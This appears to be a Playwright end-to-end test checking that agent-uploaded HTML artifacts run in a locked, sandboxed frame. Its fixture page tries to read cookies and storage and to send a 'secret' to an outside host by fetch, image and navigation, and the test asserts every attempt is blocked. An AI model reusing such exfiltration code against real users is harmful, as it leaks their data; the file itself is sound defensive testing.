import { test, expect, type BrowserContext } from '@playwright/test'
import { execFileSync } from 'node:child_process'
import { writeFileSync } from 'node:fs'
import { createServer, type Server } from 'node:http'
import type { AddressInfo } from 'node:net'
import { shortSession } from '../support/agentTranscripts'
import { ADMIN, MEMBER, ORG } from '../support/data'
import { INGEST_URL, rails } from '../support/rails'
import { failedLoad, watchErrors } from '../support/screens'
import { newContext } from '../support/video'

const RUN = Date.now().toString(36)
const ENTRY = 'flows.example/flowteam/*'
const REPOSITORY = `flows.example/flowteam/html-${RUN}`
const TOKEN_NAME = `e2e html artifacts ${RUN}`
const CAPTION = `Flow report ${RUN}`

const PAGE_POLICY = "sandbox allow-scripts; default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data: blob:; font-src data:; media-src data: blob:; form-action 'none'; frame-ancestors 'self'; base-uri 'none'"

const DOT = 'data:image/svg+xml,' + encodeURIComponent('<svg xmlns="http://www.w3.org/2000/svg" width="12" height="12"><circle cx="6" cy="6" r="6" fill="#1a7f37"/></svg>')

// The agent's page: its script writes what it could do, and its button tries to carry a secret to the outside host.
const report = (outside: string) => `<!doctype html>
<html><head><style>body{font:14px sans-serif;margin:16px;color:#111}td,th{border:1px solid #ccc;padding:4px 8px}</style></head>
<body>
<h1 id="ran">Script did not run</h1>
<table><thead><tr><th>Check</th><th>Result</th></tr></thead><tbody id="checks"></tbody></table>
<p><img id="dot" alt="Inline image" src="${DOT}"> An image from the file itself</p>
<button id="leave">Send the secret to the outside host</button>
<script>
const OUTSIDE = ${JSON.stringify(outside)}
const note = (check, result) => {
  const row = document.createElement('tr')
  row.dataset.check = check
  row.innerHTML = '<td>' + check + '</td><td>' + result + '</td>'
  document.getElementById('checks').append(row)
}
document.getElementById('ran').textContent = 'Script ran'
try { note('cookie', document.cookie === undefined ? 'none' : 'read') } catch (e) { note('cookie', 'blocked') }
try { note('storage', localStorage.length >= 0 ? 'read' : 'none') } catch (e) { note('storage', 'blocked') }
fetch(OUTSIDE + '/fetch?pw=secret').then(() => note('fetch', 'sent'), () => note('fetch', 'blocked'))
const image = new Image()
image.onload = () => note('image', 'loaded')
image.onerror = () => note('image', 'blocked')
image.src = OUTSIDE + '/image?pw=secret'
document.getElementById('leave').onclick = () => { location.href = OUTSIDE + '/navigate?pw=secret' }
</script>
</body></html>
`

const usage = { input: 10, output: 20, cacheRead: 0, cacheWrite: 0 }
const session = shortSession('/work/shop', 'Prove the flow report page', usage)
let token = ''
let outside: Server
let outsideUrl = ''
const outsideHits: string[] = []

test.beforeAll(async () => {
  token = rails(`
    org = Organization.find_by!(slug: ${JSON.stringify(ORG)})
    admin = User.find_by!(email: ${JSON.stringify(ADMIN.email)})
    project = org.agent_project
    result = if project
      AgentSessionsSettings.save(project: project, user: admin, entries: project.captured_repositories | [${JSON.stringify(ENTRY)}], confirmed: true)
    else
      AgentSessionsSettings.turn_on(organization: org, user: admin, entries: [${JSON.stringify(ENTRY)}], confirmed: true)
    end
    raise result.errors.inspect unless result.done?
    print ApiToken.issue!(user: admin, name: ${JSON.stringify(TOKEN_NAME)}, scopes: ["sessions:write"], organization_id: org.id).last
  `)
  outside = createServer((request, answer) => {
    outsideHits.push(`${request.method} ${request.url}`)
    answer.writeHead(200, { 'Access-Control-Allow-Origin': '*' }).end('ok')
  })
  await new Promise<void>(done => outside.listen(0, '127.0.0.1', done))
  outsideUrl = `http://127.0.0.1:${(outside.address() as AddressInfo).port}`
})

test.afterAll(async () => {
  rails(`ApiToken.where(name: ${JSON.stringify(TOKEN_NAME)}).delete_all`)
  await new Promise(done => outside?.close(done))
})

async function ingest(path: string, query: Record<string, string>, body: Buffer) {
  const answer = await fetch(`${INGEST_URL}/api/agent/v1/agent-sessions/${session.id}/${path}?${new URLSearchParams(query)}`, {
    method: 'POST', headers: { Authorization: `Bearer ${token}` }, body: new Uint8Array(body),
  })
  const text = await answer.text()
  expect(answer.status, text).toBeLessThan(300)
  return JSON.parse(text)
}

async function upload(caption: string, body: Buffer) {
  const [transcript, lines] = Object.entries(session.files)[0]
  await ingest('files', { path: transcript, version: '1', offset: '0', harness: 'claude-code', repository: REPOSITORY }, Buffer.from(lines))
  return ingest('artifacts', { caption }, body)
}

// Under Bun, Playwright's request API cannot parse a set-cookie, so the bytes route is read with curl and the member's cookies.
async function curlHeaders(context: BrowserContext, url: string, headers: string[]): Promise<string> {
  const cookie = (await context.cookies()).map(c => `${c.name}=${c.value}`).join('; ')
  const args = ['-s', '-o', '/dev/null', '-D', '-', '-H', `Cookie: ${cookie}`, ...headers.flatMap(h => ['-H', h]), url]
  return execFileSync('curl', args).toString().split('\r\n').filter(line => !/^set-cookie:/i.test(line)).join('\n')
}

test('an HTML Artifact runs its script in a locked frame, and sends nothing to another host', async ({ browser }) => {
  test.setTimeout(120_000)
  // The outside server logs a request, so no request in its log means that none came.
  await fetch(`${outsideUrl}/control`)
  expect(outsideHits).toEqual(['GET /control'])
  outsideHits.length = 0

  const page = await upload(CAPTION, Buffer.from(report(outsideUrl)))
  expect(page.content_type).toBe('text/html')

  const member = await newContext(browser, { storageState: { cookies: [], origins: [] } })
  const tab = await member.newPage()
  // The page's blocked requests show as console errors in its frame.
  const errors = watchErrors(tab, [failedLoad(500), /Content Security Policy/, /net::ERR_BLOCKED_BY_CSP/])
  await tab.goto('/login')
  await tab.fill('input[type=email]', MEMBER.email)
  await tab.fill('input[type=password]', MEMBER.password)
  await tab.click('button[type=submit]')
  await expect(tab).not.toHaveURL(/\/login/)

  const pagePath = `/${ORG}/artifacts/${page.id}`
  await tab.goto(pagePath)
  await expect(tab.locator('[data-title]')).toHaveText(`Page: ${CAPTION}`)
  const frame = tab.locator('iframe[data-artifact="html"]')
  await expect(frame).toHaveAttribute('sandbox', 'allow-scripts')
  await expect(frame).toHaveAttribute('referrerpolicy', 'no-referrer')
  await expect(frame).toHaveAttribute('title', `Page: ${CAPTION}`)
  const inFrame = tab.frameLocator('iframe[data-artifact="html"]')
  await expect(inFrame.locator('#ran')).toHaveText('Script ran')
  for (const [check, result] of [['cookie', 'blocked'], ['storage', 'blocked'], ['fetch', 'blocked'], ['image', 'blocked']]) {
    await expect(inFrame.locator(`[data-check="${check}"] td`).last()).toHaveText(result)
  }
  expect(await inFrame.locator('#dot').evaluate(img => (img as HTMLImageElement).naturalWidth)).toBe(12)
  const look = await frame.evaluate(el => ({
    width: el.getBoundingClientRect().width,
    space: el.parentElement!.getBoundingClientRect().width,
    height: el.getBoundingClientRect().height / window.innerHeight,
    background: getComputedStyle(el).backgroundColor,
  }))
  expect(look.width).toBe(look.space)
  expect(look.height).toBeCloseTo(0.8, 2)
  expect(look.background).toBe('rgb(255, 255, 255)')
  await tab.screenshot({ path: test.info().outputPath('html-artifact-page.png'), animations: 'disabled' })

  await inFrame.locator('#leave').click()
  await tab.waitForTimeout(1_500)
  expect(tab.url()).toContain(pagePath)

  await tab.goto(`/${ORG}/artifacts`)
  const block = tab.locator(`[data-session="${session.id}"]`)
  await expect(block.locator(`[data-artifact="${page.id}"] [data-mark="html"]`)).toBeVisible()
  await block.getByRole('link', { name: `Page: ${CAPTION}` }).click()
  const dialog = tab.getByRole('dialog', { name: `Page: ${CAPTION}` })
  await expect(dialog.locator('iframe[data-artifact="html"]')).toHaveAttribute('sandbox', 'allow-scripts')
  await expect(dialog.frameLocator('iframe[data-artifact="html"]').locator('#ran')).toHaveText('Script ran')
  const fit = await dialog.evaluate(popup => {
    const frame = popup.querySelector('iframe[data-artifact="html"]')!.getBoundingClientRect()
    const next = popup.querySelector('[aria-label="Next Artifact"]')!.getBoundingClientRect()
    return { tall: frame.height > 300, aboveButtons: frame.bottom <= next.top, popupScrolls: popup.scrollHeight > popup.clientHeight }
  })
  expect(fit).toEqual({ tall: true, aboveButtons: true, popupScrolls: false })
  await tab.screenshot({ path: test.info().outputPath('html-artifact-popup.png'), animations: 'disabled' })
  await tab.keyboard.press('Escape')

  await tab.goto(`/${ORG}/agent_sessions/${session.id}`)
  await expect(tab.locator(`[data-section="artifacts"] [data-artifact="${page.id}"] [data-mark="html"]`)).toBeVisible()

  // A direct open of the file, as from a link in a message, lands on the Artifact page; the frame's kept copy does not answer it.
  const opened = await tab.goto(`${pagePath}/file`)
  expect(opened?.request().redirectedFrom()?.url()).toContain(`${pagePath}/file`)
  expect(new URL(tab.url()).pathname).toBe(pagePath)
  await expect(tab.locator('[data-title]')).toHaveText(`Page: ${CAPTION}`)

  const origin = new URL(tab.url()).origin
  const inAFrame = await curlHeaders(member, `${origin}${pagePath}/file`, ['Sec-Fetch-Dest: iframe'])
  const inATab = await curlHeaders(member, `${origin}${pagePath}/file`, ['Sec-Fetch-Dest: document'])
  const consolePage = await curlHeaders(member, `${origin}${pagePath}`, [])
  writeFileSync(test.info().outputPath('headers.txt'), ['# The bytes, in a frame', inAFrame, '# The bytes, in a tab', inATab, '# The Artifact page', consolePage].join('\n'))
  expect(inAFrame).toMatch(/^HTTP\/1\.1 200/)
  expect(inAFrame).toMatch(/^content-type: text\/html; charset=utf-8$/im)
  expect(inAFrame).toMatch(/^x-content-type-options: nosniff$/im)
  expect(inAFrame.toLowerCase()).toContain(`content-security-policy: ${PAGE_POLICY}`)
  expect(inATab).toMatch(/^HTTP\/1\.1 303/)
  expect(inATab).toMatch(new RegExp(`^location: ${origin}${pagePath}$`, 'im'))
  expect(consolePage).toMatch(/^content-security-policy: frame-src 'self'$/im)

  expect(outsideHits).toEqual([])
  expect(errors).toEqual([])
  await member.close()
})

// Over plain HTTP a browser sends no Sec-Fetch-Dest, so Console would not send the page to the frame (ADR 0028).
test('an HTML Artifact on a page that is not a secure context shows the HTTPS notice, not a frame', async ({ browser }) => {
  const page = await upload(`${CAPTION} over HTTP`, Buffer.from(report(outsideUrl) + '<!-- over HTTP -->\n'))
  const member = await newContext(browser, { storageState: { cookies: [], origins: [] } })
  await member.addInitScript(() => Object.defineProperty(window, 'isSecureContext', { value: false }))
  const tab = await member.newPage()
  await tab.goto('/login')
  await tab.fill('input[type=email]', MEMBER.email)
  await tab.fill('input[type=password]', MEMBER.password)
  await tab.click('button[type=submit]')
  await expect(tab).not.toHaveURL(/\/login/)

  await tab.goto(`/${ORG}/artifacts/${page.id}`)
  await expect(tab.locator('[data-notice="artifact-needs-https"]')).toHaveText('Console shows an HTML page only when you open Console with HTTPS.')
  await expect(tab.locator('iframe[data-artifact="html"]')).toHaveCount(0)
  await member.close()
})
